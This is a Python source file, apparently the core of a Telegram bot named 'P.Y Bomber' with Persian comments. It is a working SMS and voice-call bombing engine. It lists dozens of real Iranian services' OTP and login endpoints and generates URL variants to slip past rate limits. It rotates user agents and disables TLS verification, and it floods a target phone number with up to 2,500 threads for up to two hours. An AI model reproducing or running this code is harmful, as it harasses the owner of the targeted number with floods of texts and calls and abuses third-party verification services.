#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
ᴘ.ʏ ʙᴏᴍʙᴇʀ — CORE
پیکربندی، ذخیره‌سازی، رجیستری سرویس‌ها، موتور ارسال.
"""

from __future__ import annotations

import logging
import os
import random
import re
import sqlite3
import threading
import time
import zlib
from concurrent.futures import ThreadPoolExecutor, wait
from urllib.parse import urlsplit

import requests
from requests.adapters import HTTPAdapter
from urllib3.exceptions import InsecureRequestWarning

requests.packages.urllib3.disable_warnings(InsecureRequestWarning)

log = logging.getLogger("pybomber")

BRAND = "ᴘ.ʏ ʙᴏᴍʙᴇʀ"


def _env(key: str, default: str = "") -> str:
    return (os.getenv(key) or default).strip()


def _int(key: str, default: int) -> int:
    try:
        return int(_env(key, str(default)))
    except ValueError:
        return default


def _bool(key: str, default: bool = False) -> bool:
    return _env(key, "1" if default else "0").lower() in ("1", "true", "yes", "on")


BOT_TOKEN = _env("BOT_TOKEN")
OWNER_IDS = [int(x) for x in re.split(r"[,\s]+", _env("OWNER_IDS")) if x.isdigit()]
FORCE_CHANNELS = [c.lstrip("@") for c in re.split(r"[,\s]+", _env("FORCE_CHANNELS")) if c]

DB_PATH = _env("DB_PATH", "data/pybomber.db")

MIN_DURATION = _int("MIN_DURATION", 5)
MAX_DURATION = _int("MAX_DURATION", 7200)
DEFAULT_DURATION = min(max(_int("DEFAULT_DURATION", 120), MIN_DURATION), MAX_DURATION)
DEFAULT_THREADS = _int("DEFAULT_THREADS", 600)
MAX_THREADS = _int("MAX_THREADS", 2500)
COOLDOWN = _int("COOLDOWN", 20)
REQUEST_TIMEOUT = _int("REQUEST_TIMEOUT", 4)
MAX_ATTACKS_PER_USER = _int("MAX_ATTACKS_PER_USER", 1)
MAX_ATTACKS_PER_OWNER = _int("MAX_ATTACKS_PER_OWNER", 3)
FAIL_STREAK_LIMIT = _int("FAIL_STREAK_LIMIT", 250)
API_VARIANTS = _int("API_VARIANTS", 80)
LOG_REQUESTS = _bool("LOG_REQUESTS", False)

DURATION_PRESETS = [30, 60, 180, 600, 1800, 7200]

OK, LIMITED, FAILED = "ok", "limited", "failed"


# ──────────────────────────── شماره تلفن ────────────────────────────
_PHONE_RE = re.compile(r"^09\d{9}$")


def normalize_phone(raw: str) -> str:
    n = re.sub(r"[\s\-()+.]", "", raw or "")
    if n.startswith("0098"):
        n = n[4:]
    if n.startswith("98") and len(n) == 12:
        n = "0" + n[2:]
    elif n.startswith("9") and len(n) == 10:
        n = "0" + n
    elif n and not n.startswith("0") and len(n) == 10:
        n = "0" + n
    return n


def is_valid_phone(raw: str) -> bool:
    return bool(_PHONE_RE.match(normalize_phone(raw)))


# ─────────────────────────── طبقه‌بند پاسخ ───────────────────────────
OK_TOKENS = (b'"ok":true', b'"status":true', b'"success":true', b'"result":true',
             b'"status":"ok"', b'"code":200', b'"error":null', b'"error":false')
LIMIT_TOKENS = (b'too many', b'too_many', b'toomany', b'rate limit', b'rate_limit',
                b'ratelimit', b'429', b'limit exceeded', b'try later')
FAIL_TOKENS = (b'"ok":false', b'"status":false', b'"success":false', b'"result":false',
               b'invalid', b'not found', b'notfound', b'captcha', b'blocked',
               b'expired', b'unauthorized', b'forbidden')


def classify(status: int, body: bytes) -> str:
    """پاسخ را به موفق، محدودشده یا ناموفق نسبت می‌دهد."""
    if status == 429:
        return LIMITED
    if status >= 400:
        return FAILED
    if not body:
        return OK
    if any(token in body for token in LIMIT_TOKENS):
        return LIMITED
    if any(token in body for token in OK_TOKENS):
        return OK
    if any(token in body for token in FAIL_TOKENS):
        return FAILED
    return OK


# ─────────────────────────── لایه ذخیره‌سازی ───────────────────────────
SCHEMA = """
CREATE TABLE IF NOT EXISTS users(
    id INTEGER PRIMARY KEY,
    username TEXT,
    first_name TEXT,
    joined_at INTEGER,
    last_seen INTEGER,
    is_blocked INTEGER DEFAULT 0,
    total_attacks INTEGER DEFAULT 0,
    total_sent INTEGER DEFAULT 0
);
CREATE TABLE IF NOT EXISTS attacks(
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    user_id INTEGER,
    target TEXT,
    mode TEXT,
    duration INTEGER,
    sent INTEGER,
    failed INTEGER,
    limited INTEGER DEFAULT 0,
    calls INTEGER,
    started INTEGER,
    ended INTEGER
);
CREATE TABLE IF NOT EXISTS blacklist(
    phone TEXT PRIMARY KEY,
    added_by INTEGER,
    added_at INTEGER,
    reason TEXT
);
CREATE TABLE IF NOT EXISTS api_scores(
    key TEXT PRIMARY KEY,
    score INTEGER DEFAULT 0,
    ok INTEGER DEFAULT 0,
    fail INTEGER DEFAULT 0,
    updated INTEGER
);
CREATE TABLE IF NOT EXISTS settings(key TEXT PRIMARY KEY, value TEXT);
CREATE INDEX IF NOT EXISTS ix_attacks_user ON attacks(user_id, id DESC);
"""


class Store:
    def __init__(self, path: str):
        self.path = path
        directory = os.path.dirname(path)
        if directory:
            os.makedirs(directory, exist_ok=True)
        self._local = threading.local()
        self._write_lock = threading.Lock()
        self._bl_lock = threading.Lock()
        self._blacklist: set[str] = set()
        self._init()

    def _conn(self) -> sqlite3.Connection:
        conn = getattr(self._local, "conn", None)
        if conn is None:
            conn = sqlite3.connect(self.path, timeout=30, check_same_thread=False)
            conn.row_factory = sqlite3.Row
            conn.execute("PRAGMA journal_mode=WAL")
            conn.execute("PRAGMA synchronous=NORMAL")
            conn.execute("PRAGMA busy_timeout=30000")
            self._local.conn = conn
        return conn

    def _write(self, sql: str, params=()) -> sqlite3.Cursor:
        with self._write_lock:
            conn = self._conn()
            cur = conn.execute(sql, params)
            conn.commit()
            return cur

    def _init(self) -> None:
        with self._write_lock:
            conn = self._conn()
            conn.executescript(SCHEMA)
            self._migrate(conn)
            conn.commit()
        with self._bl_lock:
            self._blacklist = {
                row["phone"] for row in self._conn().execute("SELECT phone FROM blacklist")
            }

    @staticmethod
    def _migrate(conn: sqlite3.Connection) -> None:
        cols = {r["name"] for r in conn.execute("PRAGMA table_info(attacks)")}
        if "limited" not in cols:
            conn.execute("ALTER TABLE attacks ADD COLUMN limited INTEGER DEFAULT 0")

    def touch_user(self, uid: int, username: str, first_name: str) -> None:
        now = int(time.time())
        self._write(
            """INSERT INTO users(id, username, first_name, joined_at, last_seen)
               VALUES(?,?,?,?,?)
               ON CONFLICT(id) DO UPDATE SET
                   username=excluded.username,
                   first_name=excluded.first_name,
                   last_seen=excluded.last_seen""",
            (uid, username or "", first_name or "", now, now),
        )

    def get_user(self, uid: int):
        row = self._conn().execute("SELECT * FROM users WHERE id=?", (uid,)).fetchone()
        return dict(row) if row else None

    def set_blocked(self, uid: int, blocked: bool) -> None:
        self._write("UPDATE users SET is_blocked=? WHERE id=?", (1 if blocked else 0, uid))

    def all_users(self):
        return [dict(r) for r in self._conn().execute("SELECT * FROM users ORDER BY joined_at DESC")]

    def log_attack(self, uid, target, mode, duration, sent, failed, limited, calls) -> None:
        now = int(time.time())
        self._write(
            """INSERT INTO attacks(user_id, target, mode, duration, sent, failed, limited, calls, started, ended)
               VALUES(?,?,?,?,?,?,?,?,?,?)""",
            (uid, target, mode, duration, sent, failed, limited, calls, now - duration, now),
        )
        self._write(
            "UPDATE users SET total_attacks=total_attacks+1, total_sent=total_sent+? WHERE id=?",
            (sent, uid),
        )

    def user_attacks(self, uid: int, limit: int = 8):
        return [
            dict(r)
            for r in self._conn().execute(
                "SELECT * FROM attacks WHERE user_id=? ORDER BY id DESC LIMIT ?", (uid, limit)
            )
        ]

    def totals(self) -> dict:
        row = self._conn().execute(
            """SELECT (SELECT COUNT(*) FROM users) AS users,
                      (SELECT COUNT(*) FROM attacks) AS attacks,
                      (SELECT COALESCE(SUM(sent),0) FROM attacks) AS sent,
                      (SELECT COALESCE(SUM(failed),0) FROM attacks) AS failed,
                      (SELECT COUNT(*) FROM attacks WHERE mode='CALL') AS calls"""
        ).fetchone()
        return {**dict(row), "blacklist": self.blacklist_size()}

    def blacklist_size(self) -> int:
        with self._bl_lock:
            return len(self._blacklist)

    def is_blacklisted(self, phone: str) -> bool:
        with self._bl_lock:
            return normalize_phone(phone) in self._blacklist

    def blacklist_add(self, phone: str, by: int, reason: str = "") -> str:
        p = normalize_phone(phone)
        self._write(
            "INSERT OR REPLACE INTO blacklist(phone, added_by, added_at, reason) VALUES(?,?,?,?)",
            (p, by, int(time.time()), reason),
        )
        with self._bl_lock:
            self._blacklist.add(p)
        return p

    def blacklist_remove(self, phone: str) -> bool:
        p = normalize_phone(phone)
        cur = self._write("DELETE FROM blacklist WHERE phone=?", (p,))
        removed = cur.rowcount > 0
        with self._bl_lock:
            self._blacklist.discard(p)
        return removed

    def blacklist_list(self, limit: int = 40):
        return [
            dict(r)
            for r in self._conn().execute(
                "SELECT * FROM blacklist ORDER BY added_at DESC LIMIT ?", (limit,)
            )
        ]

    def load_scores(self) -> dict[str, int]:
        try:
            rows = self._conn().execute("SELECT key, score FROM api_scores").fetchall()
            return {r["key"]: r["score"] for r in rows}
        except sqlite3.Error:
            return {}

    def save_scores(self, scores: dict[str, int]) -> None:
        if not scores:
            return
        now = int(time.time())
        with self._write_lock:
            conn = self._conn()
            conn.executemany(
                """INSERT INTO api_scores(key, score, updated) VALUES(?,?,?)
                   ON CONFLICT(key) DO UPDATE SET score=excluded.score, updated=excluded.updated""",
                [(k, v, now) for k, v in scores.items()],
            )
            conn.commit()

    def top_endpoints(self, limit: int = 10, best: bool = True):
        order = "DESC" if best else "ASC"
        return [
            dict(r)
            for r in self._conn().execute(
                f"SELECT key, score, ok, fail FROM api_scores ORDER BY score {order} LIMIT ?",
                (limit,),
            )
        ]


store = Store(DB_PATH)


# ─────────────────────────── رجیستری سرویس‌ها ───────────────────────────
def _api(name, url, method="POST", kind="json", body=None, params=None, call=False):
    key = f"{method}:{zlib.crc32(url.encode()):08x}"
    return {
        "key": key,
        "name": name,
        "url": url,
        "method": method,
        "kind": kind,
        "body": body or {},
        "params": params or {},
        "call": call,
    }


BASE_APIS = [
    _api("Gap", "https://core.gap.im/v1/user/add.json", "GET", "params", params={"mobile": "{t}"}),
    _api("SnappFood", "https://snappfood.ir/mobile/v4/user/loginMobileWithNoPass", body={"cellphone": "{t}"}),
    _api("Tapsi", "https://tap33.me/api/v2/user", body={"credential": {"phoneNumber": "{t}", "role": "PASSENGER"}}),
    _api("Torob", "https://api.torob.com/v4/user/phone/send-pin/", "GET", "params", params={"phone_number": "{t}"}),
    _api("Sheypoor", "https://www.sheypoor.com/api/v10.0.0/auth/send", body={"username": "{t}"}),
    _api("Okala", "https://apigateway.okala.com/api/voyager/C/CustomerAccount/OTPRegister", body={"mobile": "{t}"}),
    _api("Alibaba", "https://ws.alibaba.ir/api/v3/account/mobile/otp", body={"phoneNumber": "{t}"}),
    _api("SnappMarket", "https://api.snapp.market/mart/v1/user/loginMobileWithNoPass", params={"cellphone": "{t}"}),
    _api("SnappTrip", "https://platform-api.snapptrip.com/profile/auth/request-otp", body={"phoneNumber": "{t}"}),
    _api("Filmnet", "https://filmnet.ir/api-v2/access-token/users/{t}%20/otp", "GET", "none"),
    _api("Anar", "https://anar-store.ir/api/v1/sessions/login_request", body={"mobile_phone": "{t}"}),
    _api("Azki", "https://www.azki.com/api/core/v2/app/auth/check-login-availability", body={"phoneNumber": "{t}"}),
    _api("DrDr", "https://drdr.ir/api/v3/auth/login/mobile/init/", body={"mobile": "{t}"}),
    _api("Lendo", "https://api.lendo.ir/api/customer/auth/send-otp", body={"mobile": "{t}"}),
    _api("Kilid", "https://kilid.com/api/uaa/portal/auth/v1/otp", kind="form"),
    _api("Basalam", "https://services.basalam.com/web/v1/auth/captcha/otp-request", body={"mobile": "{t}"}),
    _api("Divar", "https://api.divar.ir/v8/authenticate/signinup/code", body={"phoneNumber": "{intl}"}),
    _api("Snapp", "https://digitalsignup.snapp.ir/ds3/api/v3/otp", body={"cellphone": "{t}"}),
    _api("Pindo", "https://api.pindo.ir/v1/user/login-register/", body={"phone": "{t}"}),
    _api("MeliGold", "https://melligold.com/api/v1/authentication/login-register/", body={"mobile": "{t}"}),
    _api("Talasea", "https://api.talasea.app/api/auth/sentOTP", body={"phoneNumber": "{t}"}),
    _api("WallGold", "https://api.wallgold.ir/api/v1/auth/otp/send", body={"mobileNumber": "{t}"}),
    _api("Jabama", "https://gw.jabama.com/api/v4/account/send-code", body={"mobile": "{t}"}),
    _api("SnappDoctor", "https://api.snapp.doctor/userauth/otp", "GET", "params", params={"mobile": "{t}"}),
    _api("SnappTaxi", "https://app.snapp.taxi/api/api-passenger-oauth/v3/mutotp", body={"cellphone": "{t}"}),
    _api("Bamilo", "https://www.bamilo.com/api/rest/v1/mobile/request-login-code", body={"phone": "{t}"}),
    _api("Digikala", "https://api.digikala.com/v1/user/authenticate/", body={"username": "{t}"}),
    _api("Zarinpal", "https://api.zarinpal.com/otp/v1/request", body={"mobile": "{t}"}),
    _api("Nobat", "https://api.nobat.ir/patient/login/phone", body={"mobile": "{t}"}),
    _api("Digify", "https://backend.digify.shop/user/merchant/otp/", body={"phone_number": "{t}"}),
    _api("Tlyn", "https://my.tlyn.ir/api/v1/auth/send-otp", body={"phone_number": "{t}"}),
    _api("MilliGold", "https://milli.gold/api/v1/public/otp", body={"mobileNumber": "{intl}"}),
    _api("Saraf", "https://api.saraf.app/v2/account/login", body={"phone": "{t}"}),
    _api("Shab", "https://api.shab.ir/api/fa/sandbox/v_1_4/auth/login-otp", body={"mobile": "{t}"}),
    _api(
        "Ghabzino",
        "https://application2.billingsystem.ayantech.ir/WebServices/Core.svc/requestActivationCode",
        body={"Parameters": {"MobileNumber": "{t}"}},
    ),
    _api("CafeBazaar", "https://account.cafebazaar.ir/api/v2/auth/otp/request", body={"phone": "{t}"}),
    _api("Zitel", "https://api.zitel.ir/api/v1/auth/otp", body={"mobile": "{t}"}),
    _api("Aqara", "https://api.aqara.ir/v1/user/otp", body={"phone": "{t}"}),
    _api("Codal", "https://api.codal.ir/v1/auth/otp", body={"mobile": "{t}"}),
    _api("TapsiFood", "https://api.tapsi.cab/v1/user/otp", body={"phoneNumber": "{t}"}),
    _api("Banimode", "https://api.banimode.com/v1/auth/otp", body={"mobile": "{t}"}),
    _api("Modiseh", "https://api.modiseh.com/v1/auth/otp", body={"mobile": "{t}"}),
    _api("CALL-Torob", "https://api.torob.com/v4/user/phone/send-voice-otp/", "GET", "params",
         params={"phone_number": "{t}"}, call=True),
    _api("CALL-Alibaba", "https://ws.alibaba.ir/api/v3/account/call/otp", body={"phoneNumber": "{t}"}, call=True),
    _api("CALL-Divar", "https://api.divar.ir/v8/authenticate/signinup/code",
         body={"phoneNumber": "{intl}", "method": "call"}, call=True),
    _api("CALL-Snapp", "https://digitalsignup.snapp.ir/ds3/api/v3/otp",
         body={"cellphone": "{t}", "attestation_method": "call"}, call=True),
]

_SUBDOMAINS = ["api", "ws", "core", "gw", "platform", "app", "services", "mobile"]
_VERSIONS = ["v1", "v2", "v3", "v4", "v5"]
_VER_RE = re.compile(r"/v\d+(?:\.\d+)*/")


def _variants(base: dict, count: int) -> list[dict]:
    host = urlsplit(base["url"]).hostname or ""
    out: list[dict] = [dict(base)]

    for version in _VERSIONS:
        swapped = _VER_RE.sub(f"/{version}/", base["url"], count=1)
        if swapped != base["url"]:
            out.append({**base, "url": swapped})

    if host:
        for sub in _SUBDOMAINS:
            if not host.startswith(sub + "."):
                out.append({**base, "url": base["url"].replace(host, f"{sub}.{host}", 1)})

    if not base["url"].endswith("/"):
        out.append({**base, "url": base["url"] + "/"})

    guard = 0
    while len(out) < count and guard < count * 6:
        guard += 1
        clone = dict(random.choice(out))
        sep = "&" if "?" in clone["url"] else "?"
        clone["url"] = f"{clone['url']}{sep}v={random.randint(1, 99999)}"
        out.append(clone)

    trimmed = out[:count]
    for item in trimmed:
        item["key"] = f"{item['method']}:{zlib.crc32(item['url'].encode()):08x}"
    return trimmed


def _build_pool() -> list[dict]:
    pool: list[dict] = []
    seen: set[str] = set()
    for base in BASE_APIS:
        for variant in _variants(base, API_VARIANTS):
            if variant["key"] in seen:
                continue
            seen.add(variant["key"])
            pool.append(variant)
    random.shuffle(pool)
    return pool


ALL_APIS = _build_pool()
SMS_APIS = [a for a in ALL_APIS if not a["call"]]
CALL_APIS = [a for a in ALL_APIS if a["call"]]

log.info("pool: %s endpoints (%s sms / %s call)", len(ALL_APIS), len(SMS_APIS), len(CALL_APIS))


# ───────────────────────────── موتور ارسال ─────────────────────────────
USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Linux; Android 14; SM-S918B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_4 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Mobile/15E148",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
]

BASE_HEADERS = {
    "Accept": "application/json, text/plain, */*",
    "Accept-Language": "fa-IR,fa;q=0.9,en;q=0.8",
    "Connection": "keep-alive",
    "Cache-Control": "no-cache",
}


class Scheduler:
    """ترتیب اجرا بر پایه امتیاز تاریخی هر سرویس، با بازچینش دوره‌ای."""

    REBUILD_EVERY = 2.0

    def __init__(self, apis: list[dict]):
        self._apis = apis
        historic = store.load_scores()
        self._scores = {a["key"]: historic.get(a["key"], 0) for a in apis}
        self._lock = threading.Lock()
        self._order = list(apis)
        self._cursor = 0
        self._last = 0.0

    def next(self) -> dict | None:
        with self._lock:
            now = time.monotonic()
            if now - self._last >= self.REBUILD_EVERY:
                self._rebuild(now)
            if not self._order:
                return None
            api = self._order[self._cursor % len(self._order)]
            self._cursor += 1
            return api

    def _rebuild(self, now: float) -> None:
        self._last = now
        self._order.sort(key=lambda a: (-self._scores[a["key"]], random.random()))
        if self._order:
            shift = random.randrange(len(self._order))
            self._order = self._order[shift:] + self._order[:shift]
        self._cursor = 0

    def hit(self, api: dict, result: str) -> None:
        with self._lock:
            current = self._scores[api["key"]]
            if result == OK:
                self._scores[api["key"]] = min(60, current + 2)
            elif result == LIMITED:
                self._scores[api["key"]] = max(-40, current - 0)
            else:
                self._scores[api["key"]] = max(-40, current - 2)

    def snapshot(self) -> dict[str, int]:
        with self._lock:
            return dict(self._scores)


class TokenBucket:
    def __init__(self, rate: float):
        self.rate = rate
        self.capacity = max(rate, 1.0)
        self._tokens = self.capacity
        self._ts = time.monotonic()
        self._lock = threading.Lock()

    def take(self) -> None:
        with self._lock:
            now = time.monotonic()
            self._tokens = min(self.capacity, self._tokens + (now - self._ts) * self.rate)
            self._ts = now
            if self._tokens >= 1.0:
                self._tokens -= 1.0
                return
            delay = (1.0 - self._tokens) / self.rate
        time.sleep(min(delay, 0.2))


class Engine:
    def __init__(self, target: str, mode: str = "SMS", uid: int = 0,
                 threads: int | None = None, rate: float = 0):
        self.target = normalize_phone(target)
        self.intl = "+98" + self.target[1:] if self.target.startswith("0") else self.target
        self.mode = mode.upper()
        self.uid = uid
        self.threads = max(1, min(threads or DEFAULT_THREADS, MAX_THREADS))
        self.bucket = TokenBucket(rate) if rate else None

        self._stop = threading.Event()
        self._lock = threading.Lock()
        self.sent = 0
        self.failed = 0
        self.limited = 0
        self.calls = 0
        self._started_at = 0.0
        self.abort_reason = ""

    @property
    def stopped(self) -> bool:
        return self._stop.is_set()

    def stop(self, reason: str = "") -> None:
        if reason:
            self.abort_reason = reason
        self._stop.set()

    def _pool(self) -> list[dict]:
        if self.mode == "CALL":
            return CALL_APIS
        if self.mode == "NUCLEAR":
            return ALL_APIS
        return SMS_APIS

    def _render(self, value):
        if isinstance(value, dict):
            return {k: self._render(v) for k, v in value.items()}
        if isinstance(value, str):
            return value.replace("{t}", self.target).replace("{intl}", self.intl)
        return value

    def _fire(self, api: dict, session: requests.Session) -> str:
        headers = {**BASE_HEADERS, "User-Agent": random.choice(USER_AGENTS)}
        url = self._render(api["url"])
        kwargs = {"headers": headers, "timeout": (REQUEST_TIMEOUT, REQUEST_TIMEOUT), "verify": False}
        try:
            if api["method"] == "GET":
                resp = session.get(url, params=self._render(api["params"]), **kwargs)
            elif api["kind"] == "form":
                resp = session.post(url, data=self._render(self.target), **kwargs)
            elif api["kind"] == "none":
                resp = session.post(url, **kwargs)
            else:
                resp = session.post(url, json=self._render(api["body"]), **kwargs)

            try:
                body = resp.content[:4096].lower()
            except requests.RequestException:
                body = b""

            result = classify(resp.status_code, body)
            if LOG_REQUESTS:
                log.debug("%s %s │ %s │ %s", api["method"], url, resp.status_code, result)
            return result
        except requests.RequestException as exc:
            if LOG_REQUESTS:
                log.debug("%s %s │ exc │ %s", api["method"], url, exc)
            return FAILED

    def _worker(self, scheduler: Scheduler) -> None:
        session = requests.Session()
        adapter = HTTPAdapter(pool_connections=1, pool_maxsize=4, max_retries=0)
        session.mount("https://", adapter)
        session.mount("http://", adapter)

        local = {"sent": 0, "failed": 0, "limited": 0, "calls": 0, "total": 0}
        streak = 0
        last_flush = time.monotonic()

        try:
            while not self._stop.is_set():
                api = scheduler.next()
                if api is None:
                    break
                if self.bucket:
                    self.bucket.take()

                result = self._fire(api, session)
                scheduler.hit(api, result)

                if result == OK:
                    local["sent"] += 1
                    if api["call"]:
                        local["calls"] += 1
                    streak = 0
                elif result == LIMITED:
                    local["limited"] += 1
                    streak = 0
                else:
                    local["failed"] += 1
                    streak += 1
                    if streak >= FAIL_STREAK_LIMIT:
                        self.stop("شکست پیاپی سرویس‌ها")
                        break
                local["total"] += 1

                now = time.monotonic()
                if local["total"] >= 20 or now - last_flush >= 0.4:
                    with self._lock:
                        self.sent += local["sent"]
                        self.failed += local["failed"]
                        self.limited += local["limited"]
                        self.calls += local["calls"]
                    local = {"sent": 0, "failed": 0, "limited": 0, "calls": 0, "total": 0}
                    last_flush = now
        finally:
            with self._lock:
                self.sent += local["sent"]
                self.failed += local["failed"]
                self.limited += local["limited"]
                self.calls += local["calls"]
            session.close()

    def snapshot(self, elapsed: float) -> dict:
        with self._lock:
            sent, failed, limited, calls = self.sent, self.failed, self.limited, self.calls
        attempts = sent + failed + limited
        return {
            "sent": sent,
            "failed": failed,
            "limited": limited,
            "calls": calls,
            "attempts": attempts,
            "accuracy": (sent / attempts * 100) if attempts else 0.0,
            "elapsed": elapsed,
            "rps": sent / max(elapsed, 1.0),
            "threads": self.threads,
            "mode": self.mode,
            "target": self.target,
        }

    def run(self, duration: int, on_progress=None) -> dict:
        base = {"sent": 0, "failed": 0, "limited": 0, "calls": 0, "attempts": 0,
                "accuracy": 0.0, "elapsed": 0, "rps": 0, "threads": self.threads,
                "mode": self.mode, "target": self.target}
        if self.mode != "CALL" and store.is_blacklisted(self.target):
            return {**base, "blocked": True}

        apis = self._pool()
        if not apis:
            return base

        self._stop.clear()
        scheduler = Scheduler(apis)
        self._started_at = time.monotonic()
        deadline = self._started_at + duration
        worker_count = min(self.threads, max(1, len(apis) * 2))

        flusher = threading.Thread(target=self._flush_loop, args=(scheduler,), daemon=True)
        flusher.start()

        with ThreadPoolExecutor(max_workers=worker_count) as pool:
            futures = [pool.submit(self._worker, scheduler) for _ in range(worker_count)]
            while time.monotonic() < deadline and not self._stop.is_set():
                time.sleep(0.5)
                if on_progress:
                    try:
                        on_progress(self.snapshot(time.monotonic() - self._started_at))
                    except Exception:
                        log.exception("progress callback failed")
            self._stop.set()
            wait(futures, timeout=REQUEST_TIMEOUT + 3)

        store.save_scores(scheduler.snapshot())
        result = self.snapshot(time.monotonic() - self._started_at)
        log.info("attack uid=%s target=%s mode=%s dur=%s sent=%s limited=%s failed=%s rps=%.1f",
                 self.uid, self.target, self.mode, duration,
                 result["sent"], result["limited"], result["failed"], result["rps"])
        return result

    def _flush_loop(self, scheduler: Scheduler) -> None:
        while not self._stop.wait(6.0):
            try:
                store.save_scores(scheduler.snapshot())
            except sqlite3.Error:
                pass
